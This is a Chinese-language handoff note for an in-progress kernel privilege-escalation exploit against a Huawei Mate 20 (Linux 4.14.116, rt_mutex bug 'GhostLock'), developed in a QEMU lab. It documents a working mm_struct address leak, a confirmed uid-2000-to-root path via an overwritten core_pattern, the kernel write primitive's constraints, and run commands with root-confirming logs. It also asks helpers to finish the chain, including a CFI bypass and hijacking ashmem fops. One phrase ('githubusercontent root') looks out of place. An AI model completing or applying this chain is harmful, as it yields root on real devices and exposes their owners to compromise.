# 交接文档：HMA-AL00 GhostLock 提权 —— 当前困境与全部实况

> 写给接手的人/外援。目标是把"在本机 QEMU 靶场上从 uid 2000 拿到 uid 0"
> 这件事做完。**下面每条结论都附了证据文件，可直接复跑。**
> 本文档取代此前所有"当前状态"叙述。

---

## 0. 一句话

**漏洞、提权出口、写原语语义都已打通；唯一卡点是"泄漏到的 `mm_struct`
无法被释放"，导致回收链的起点就不成立。**

---

## 1. 目标与环境

| 项 | 值 |
|---|---|
| 设备 | HUAWEI HMA-AL00（Mate 20），Kirin 980，HarmonyOS 4.0.0 |
| 内核 | **Linux 4.14.116** aarch64，clang9+LTO（真机）；本机用华为 GPL 源码以 gcc 8.4 重编 |
| 漏洞 | **CVE-2026-43499 "GhostLock"**：`rt_mutex_start_proxy_lock()` 失败路径调 `remove_waiter()`，清的是 `current->pi_blocked_on` 而不是 `waiter->task` 的（`rtmutex.c:1847`） |
| 攻击者 | **uid 2000，零 capability**（`CapEff=0`） |
| 靶场 | QEMU TCG，`-machine virt -cpu cortex-a76 -smp 8 -m 2048`，cmdline 必须带 `hhee_enable=false cma=0` |
| 关键内核开关 | `panic_on_oops=1`（一 OOPS 即重启）、`kptr_restrict=0`（**uid2000 可读 kallsyms 真实地址**）、`show_unhandled_signals=0`、`print_fatal_signals=0`（需 cmdline 打开） |

复跑命令：

```bash
cd /home/fangqiyu/projects/mate20-root
# 启动内核跑到用户态（约 60~90s）
TIMEOUT=250 bash scripts/boot-offline.sh
# 带 payload（自动重打 initramfs）
TIMEOUT=800 bash scripts/run-exploit.sh exploit/build/<bin> <logname> 800 \
    0xffffffc000000000,0xfffffffe00000000
# 偏移回归（必须 110/110）
python3 scripts/verify-offsets.py
```

---

## 2. 已打通的部分（可直接用）

### 2.1 KernelSnitch 泄漏 `mm_struct`（uid 2000，多次复现）

`exploit/tools/ksnitch.c`。侧信道：私有 futex 的哈希桶是
`jhash2([mm_lo, mm_hi, page_lo, page_hi], initval=addr%PAGE) & 0x7ff`
（**华为把 `struct futex_key.both` 的字段顺序改成了 `{ptr(mm), word(addr), offset}`**，
与上游相反；用第 26 轮 gdb 真值验证过厂商序得 630 = 内核真实桶）。

用一个 1024 线程的 pile 把这个桶堵住，再扫描候选地址，被"带慢"的地址就与
pile 同桶。三阶段（慢 → 拆 pile 后快 → 重建后再慢）确认碰撞，然后对
`[0xffffffc000000000, +2GB)` 的线性映射区做 `[mm]` 爆破。

实测（`work/logs/ks-scan32k-r4.log`）：

```
[ks] best=21/21 mm=0xffffffef3776c980
[ks] model predicted_hit=1/1 (100%) predicted_miss=24/24 (100%)
[ks] MM_LEAKED=0xffffffef3776c980
```

另外两次：`17/17`、`19/19`。

**关键调参（`exploit/Makefile`，已写明原因，勿改回）**：
`KS_THREADS=1024`（512 时 pile 只有 35x，128 时 22x，直接导致 0 确认）、
`KS_SCAN=32768`（4096 时样本不足，只能撞出 3 个冲突 < 门槛 4）。

### 2.2 提权出口：`core_pattern`（**不需要 task_struct 地址**）

`exploit/tools/probe_core.c`。这是本轮最重要的路线性成果。

- 只用一次"任意 8 字节写"把 **全局符号** `core_pattern` 指到我们自己的程序，
  内核就会在 core dump 时以 **uid 0 / 全 capability** 执行它。
- **判别性实验**（不是"githubusercontent root 下自称成功"）：root 只做
  "写 core_pattern"，随后 **fork 出 uid 2000 的子进程**，由它自己写 helper、
  自己 `PR_SET_DUMPABLE`、自己真实 SIGSEGV：

```
[cp] victim uid=2000 euid=2000
[cp] victim staged helper: ok
[cp] victim status=139 signal=11
helper_uid=0 helper_euid=0
CapEff:	0000007fffffffff
[cp] RESULT: KERNEL-EXEC-AS-ROOT confirmed (uid-2000 crash -> uid-0 helper)
```

  证据：`work/logs/cp-probe-r2.log`。

- **`modprobe_path` 已实测排除**：`__request_module()` 先做
  `atomic_dec_if_positive(&kmod_concurrent_max)`，本内核启动就把 50 个名额耗尽，
  根本到不了 `call_modprobe()`。内核日志：
  `request_module: kmod_concurrent_max (0) close to 0 ... throttling`
  （`work/logs/mp-probe-r2.log`）。**写 modprobe_path 在本机无任何效果。**
- 附带排除一个假失败：这套 initramfs **没有 `/bin/sh`**，helper 必须是**静态 ELF**。

### 2.3 写原语的真实语义（DWARF 定案）

`rt_mutex_adjust_prio_chain` 里**只有一个** `brk #0x800`（`0xffffff800811e888`，
6 个 `b.ne` 指向它）。`addr2line` 映射：

```
rt_mutex_top_waiter          kernel/locking/rtmutex_common.h:69
rt_mutex_adjust_prio_chain   kernel/locking/rtmutex.c:784
```

```c
/* 华为这版没有 NULL 检查 */
w = rb_entry(lock->waiters.rb_leftmost, struct rt_mutex_waiter, tree_entry);
BUG_ON(w->lock != lock);
```

两条结论：

1. `waiters_leftmost` 不能为 NULL，且它指向的 waiter 必须 `->lock == lock`。
   **这个 waiter 不必是被 walk 的那个 A**，可以放在我们自己的页里 ——
   **所以满足该断言不需要知道 A（内核栈）的地址。**
2. **写是"指针写"，不是"任意值写"**。`__rb_erase_augmented`
   （`include/linux/rbtree_augmented.h:176-190`）单子节点路径：

```c
parent = __rb_parent(pc);                       /* = *(A+0x00) & ~3，我们控制 */
__rb_change_child(node, child, parent, root);   /* *(parent+8)=child 或 *(parent+0x10)=child */
if (child) { child->__rb_parent_color = pc; }   /* 副作用：*(VALUE) = pc */
```

   ⇒ 写 `*(TARGET) = VALUE`，且 **`VALUE` 必须是合法可写内核指针**（副作用会解引用它）。

   **因此"把 `core_pattern` 写成 `|/tmp/h\0"` 这种写字符串是做不到的** ——
   `0x00682f706d742f7c` 不是指针，副作用那步必崩。这也解释了参考实现
   为什么只写 `init_cred`、`ashmem_misc.fops` 这类**指针字段**。

### 2.4 关键的移植差异（⚠️ 最容易踩的坑）

参考实现 `refs/ghostlock-hlk-al00/exploit/ghost1.c`（同厂商 4.14.116，真机可用）
把 `prio` 打在 `waiter+0x40`，说明**它目标内核没有 `CONFIG_HW_FUTEX_PI`**。

本目标**有**：

```
tree_entry 0x00 | pi_tree_entry 0x18 | task 0x30 | lock 0x38
major_prio 0x40 | major_only 0x44 | qos 0x48 | vip_prio 0x4c
prio 0x50 | deadline 0x58
```

不只是偏移差 16 字节：`hw_pi.h` 的 `waiter_less()` 依次比 `qos → vip_prio → prio`，
`rt_mutex_waiter_equal()` 把这些字段都算进去，`can_all_pi()` 要求 `!major_only`。
**只改 prio 会让 `rt_mutex_waiter_equal()` 为真 → walk 直接短路退出**。
所以 fake page 布局与 stamp 参数**不能照抄**，必须按本内核重推。

---

## 3. 当前的困境（唯一卡点）

### 3.1 路线

```
KernelSnitch → mm 地址 → S = mm & ~0x7fff（order-3 slab 基址）
→ 释放该 slab，让它回到 buddy free_area[3]
→ 用可控内容重占这 32 KiB ⇒ 得到"地址已知 ∩ 内容可控"的内核页
→ 把 fake rt_mutex / fake task 放进去，用 rb_erase 指针写打一个全局指针
→ 提权
```

### 3.2 卡在哪：**`mm` 根本没有被释放**

GDB（`QEMU_DEBUG=1` → gdbstub `:1247`，`aarch64-linux-gdb`）在释放阶段之后
直接读泄漏到的 `mm_struct`（DWARF：`mm_users` @0x48、`mm_count` @0x4c）：

```
第一次（做完 kill + close memfd，未做任何额外处理）：
  mm_users = 0
  mm_count = 8        ← 正好一个 vCPU 一份
```

`mm_users=0` 但 `mm_count=8` ⇒ `__mmdrop()` 不会跑 ⇒ `mm_struct` 仍在 slab 里。

**这解释了此前所有反常现象**：给回收链加逐步采样后，五个阶段的
`total_objects / slabs / partial / objects_partial / cpu_slabs` **逐字节不变**
（`work/logs/r50-diag-r4.log`）：

```
before free:            total_objects=756 slabs=21 partial=14 objects_partial=392 cpu_slabs=3
after seed/pre free:    total_objects=756 slabs=21 partial=14 objects_partial=392 cpu_slabs=3
DIAG after leak close:  total_objects=756 slabs=21 partial=14 objects_partial=392 cpu_slabs=3
DIAG after drain:       total_objects=756 slabs=21 partial=14 objects_partial=392 cpu_slabs=3
after spray:            total_objects=756 slabs=21 partial=14 objects_partial=392 cpu_slabs=3
```

不是采样 bug（`slab_sysfs()` 每次新开 fd），也不是 SLUB 记账特殊 ——
**是一个对象都没被释放过**。此前关于"丢弃顺序/per-CPU 链表/伙伴合并"的
所有分析，都是在讨论一个没发生的释放。

那 8 个引用是 **`active_mm` 惰性 TLB 借用**：某 CPU 在跑内核线程
（kworker/ksoftirqd/swapper）而当时 `current->mm` 是这个 mm 时，
它在切走前 `mmgrab()` 一次。这些引用不在任务引用里，杀进程/关 memfd 都不会让它们消失。

### 3.3 已经做的两个修正

1. **`drop_active_mm()`**：给每个 CPU 各投一个短命线程（`sched_setaffinity` 绑核 +
   `sched_yield`/`usleep`），迫使每个 CPU 真的切到用户任务 ——
   从内核线程切到用户任务时 `finish_task_switch()` 会对 `rq->prev_mm` 调 `mmdrop()`。
   实测有效：**`mm_count` 8 → 1**（`work/diag/gdbout2.txt`）。

2. **丢弃改用 `shrink`，且放在 leaker 释放之后**（原来放在之前，顺序错误）。
   依据 `mm/slub.c`：
   - `__slab_free`：`if ((!new.inuse || !prior) && !was_frozen)` —— 满 slab 的
     **第一次**释放只是把它冻结并 `put_cpu_partial()`；此后 `was_frozen`
     直接 `FREE_FROZEN` 返回，**永不丢弃**。
   - `put_cpu_partial(drain)`：只有**已有链 `pobjects > cpu_partial`** 才
     `unfreeze_partials()`。
   - `unfreeze_partials():2430`：`!new.inuse && n->nr_partial >= s->min_partial` 才丢弃。
   - **`__kmem_cache_shrink():4348`**：先 `flush_all()`（对**每个 CPU** 跑
     `__flush_cpu_slab()` → `unfreeze_partials()`），第二趟遍历 node partial，
     `if (free == page->objects) discard_slab()` —— **不检查 `min_partial`**。
     ⇒ 这是本内核上唯一**可控**的丢弃杠杆。

   实测 `shrink` 确实生效（`work/logs/r50-shp-r9.log`）：
   `partial 14→19`、`objects_partial 399→482`、`cpu_slabs 5→0`，
   但 **`slabs` 仍 22、`total_objects` 仍 792 —— 没有任何 slab 被丢弃**，
   因为它不是"全空"（目标 slab 里还压着没释放的对象）。

### 3.4 现在精确的状态

```
[leak] mm=0xffffffd3772ede80 target_page=0xffffffd3772e8000
DIAG after leak close: total_objects=792 slabs=22 partial=14 objects_partial=399 cpu_slabs=5
DIAG after drain:      total_objects=792 slabs=22 partial=14 objects_partial=399 cpu_slabs=5
DIAG after shrink:     total_objects=792 slabs=22 partial=19 objects_partial=482 cpu_slabs=0
after spray:           total_objects=792 slabs=22 ...
```

`mm_count` 已能从 8 压到 1，但**最后那 1 个引用没有消失**，所以对象始终没回到 slab。
候选解释：最后一个是 `mmput_async()` 的 workqueue 回调尚未执行，
或来自某个我们还没识别的持有者。

---

## 4. 需要外援回答的具体问题

1. **如何可靠地把 `mm_count` 打到 0？**
   目前的 churn（40 轮 × 每 CPU 一个短命线程 + `usleep(300ms)`）只能到 1。
   是否需要显式等待 `mmput_async` 的 workqueue？是否要先 `membarrier`？
   有没有更可靠的方式让某个 mm 立刻被回收（例如让持有者进程 `exec` 后单 CPU 退出）？

2. **有没有绕过回收的替代路径？**
   我们真正需要的是"**地址已知 ∩ 内容可控**"的内核对象。回收 mm slab 只是
   其中一种。已知：`/proc/kallsyms` 在 uid2000 可读（全局符号地址全掌握），
   但 `.bss/.data` 内容不可控；`setxattr`/`msg_msg` 内容可控但地址未知。
   有没有第三个同时满足二者的对象？

3. **`HW_FUTEX_PI` 布局下 fake page 的完整字段表。**
   `refs/ghostlock-hlk-al00/exploit/ghost1.c` 的布局是为无该选项的内核写的。
   需要按 `qos/vip_prio/major_only/prio` 四个字段参与比较的语义，重推：
   fake `rt_mutex`（wait_lock / waiters.rb_root / waiters.leftmost / owner）、
   fake waiter、fake task 各字段取值，使 walk 走到 `rt_mutex_dequeue_pi`
   且不触发 `BUG_ON(w->lock != lock)`。

4. **指针写打 `ashmem_misc.fops` 再劫持 `/dev/ashmem` 的可行性。**
   本内核 `CONFIG_ASHMEM=y`、`/dev/ashmem` 存在（`crw-rw-rw-`，initramfs 可建节点），
   符号 `ashmem_misc=0xffffff800a6e3bd0`、`ashmem_fops=0xffffff80096fdef0`。
   4.14 有 **CFI（`CONFIG_CFI_CLANG`）**，参考实现是通过 `.cfi_jt` 跳板地址绕过的；
   需要确认本内核的 CFI 是否真的启用、如何取得跳板地址。

---

## 5. 文件地图

| 路径 | 说明 |
|---|---|
| `exploit/tools/ksnitch.c` | mm 泄漏（已可用） |
| `exploit/tools/mm_reclaim_probe.c` | 回收实验台（当前主战场，含 `drop_active_mm` / `shrink` / 逐步采样） |
| `exploit/tools/probe_core.c` | 提权出口验证（uid2000 → uid0） |
| `exploit/tools/probe_modprobe.c` | 排除 modprobe_path |
| `exploit/include/target_hma_al00.h` | 全部偏移/符号（`verify-offsets.py` 回归 110 项） |
| `work/analysis/rtac.txt` | `rt_mutex_adjust_prio_chain` 反汇编 |
| `work/diag/gdbout.txt` / `gdbout2.txt` | GDB 读到的 `mm_users`/`mm_count` |
| `work/logs/ks-scan32k-r4.log` | 21/21 泄漏 |
| `work/logs/cp-probe-r2.log` | core_pattern 提权出口 |
| `work/logs/r50-diag-r4.log` | 计数器全程不变 |
| `work/logs/r50-shp-r9.log` | shrink 生效但无丢弃 |
| `notes/REFSPEC-PORTING-DELTAS.md` | 参考实现哪些能抄、哪些不能 |
| `notes/ROUND50-LEAK-AND-VEHICLE.md` | 本轮完整记录（含推导） |
| `notes/CURRENT-STATE.md` | 旧的权威状态（回收部分已被本文取代） |

---

## 6. 环境备注

- 内核构建产物：`build/kout-arm64/vmlinux`（6.5MB DWARF）+ `build/System.map`
- 交叉工具链：`toolchain/aarch64--glibc--stable-2020.02-2/bin/aarch64-linux-{gcc,gdb,addr2line,objdump}`
- 改内核后必须重跑：`verify-offsets.py` → `measure-carriers.py --write` → `gen-target.py`
- 单次 QEMU 回收实验约 8~12 分钟（TCG），所以每个实验都应设计成"一次给出布尔结论"
